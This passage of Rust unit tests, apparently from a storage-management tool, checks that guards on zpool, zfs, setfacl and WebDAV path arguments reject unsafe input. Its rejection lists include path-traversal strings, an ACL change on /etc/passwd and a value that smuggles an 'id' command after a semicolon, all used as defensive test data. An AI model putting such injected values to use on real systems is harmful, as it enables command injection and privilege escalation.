        assert!(
            ok(
                "zpool",
                &["create", "-O", "mountpoint=/etc", "tank", "/dev/sdb"]
            )
            .is_err()
        );
        assert!(ok("zfs", &["list", "-o"]).is_err());
        assert!(ok("zfs", &["list", "-Hp", "-o", "-r"]).is_err()); // 选项值不能以 - 开头偷渡 flag
    }

    #[test]
    fn webdav_binding_validators_reject_traversal_and_root_escape() {
        for good in ["docs", "a_b-1.2", "A1"] {
            assert!(validate_webdav_binding_name(good).is_ok(), "{good}");
        }
        for bad in [
            "",
            ".hidden",
            "..",
            "a/b",
            "a\\b",
            "bad name",
            "中文",
            &"x".repeat(65),
            "a\nb",
        ] {
            assert!(validate_webdav_binding_name(bad).is_err(), "{bad:?}");
        }
        for good in [
            "/mnt/tank/share",
            "/mnt/tank/ds/sub/dir",
            "/system-data/share",
        ] {
            assert!(validate_webdav_source_path(good).is_ok(), "{good}");
        }
        for bad in [
            "/mnt/",
            "/mnt",
            "/system-data/",
            "/etc",
            "/mnt/../etc",
            "/mnt/tank/./x",
            "/mnt//x",
            "/mnt/tank/x/",
            "mnt/x",
        ] {
            assert!(validate_webdav_source_path(bad).is_err(), "{bad}");
        }
    }

    #[test]
    fn setfacl_guard_allows_only_non_recursive_mnt_acls() {
        for good in [
            vec!["-m", "u:alice:rwx", "/mnt/tank/share"],
            vec!["-m", "g:grp:r-x", "-m", "m::rwx", "/mnt/tank/share/sub"],
            vec!["-m", "d:m::rwx", "/mnt/tank/share"],
            vec!["-m", "u::rw-", "/mnt/tank/share/file.txt"],
        ] {
            let owned: Vec<String> = good.iter().map(|s| s.to_string()).collect();
            assert!(guard_setfacl(&owned).is_ok(), "{good:?}");
            assert!(guard_program("setfacl", &owned).is_ok(), "{good:?}");
        }
        for bad in [
            vec!["-m", "u:alice:rwx", "/etc/passwd"],
            vec!["-m", "u:alice:rwx", "/mnt/tank"],
            vec!["-m", "u:alice:rwx", "/mnt/tank/../x"],
            vec!["-R", "-m", "u:alice:rwx", "/mnt/tank/share"],
            vec!["-b", "/mnt/tank/share"],
            vec!["-m", "o::rwx", "/mnt/tank/share"],
            vec!["-m", "u:alice:rwx;id", "/mnt/tank/share"],
            vec!["-m", "u:alice:rw", "/mnt/tank/share"],
            vec!["-x", "u:alice", "/mnt/tank/share"],
        ] {
            let owned: Vec<String> = bad.iter().map(|s| s.to_string()).collect();
            assert!(guard_setfacl(&owned).is_err(), "{bad:?}");
        }
        assert!(valid_zfs_set_prop("acltype", "posix"));
        assert!(valid_zfs_set_prop("acltype", "off"));
        assert!(!valid_zfs_set_prop("acltype", "noacl"));
        assert!(valid_zfs_set_prop("aclmode", "passthrough"));
        assert!(valid_zfs_set_prop("aclinherit", "passthrough"));
        assert!(!valid_zfs_set_prop("aclmode", "everyone"));
        assert!(
            guard_program(
                "zfs",
                &["set", "acltype=posix", "tank/main"]
                    .map(str::to_string)
                    .as_slice()
            )
            .is_ok()
        );
    }
}
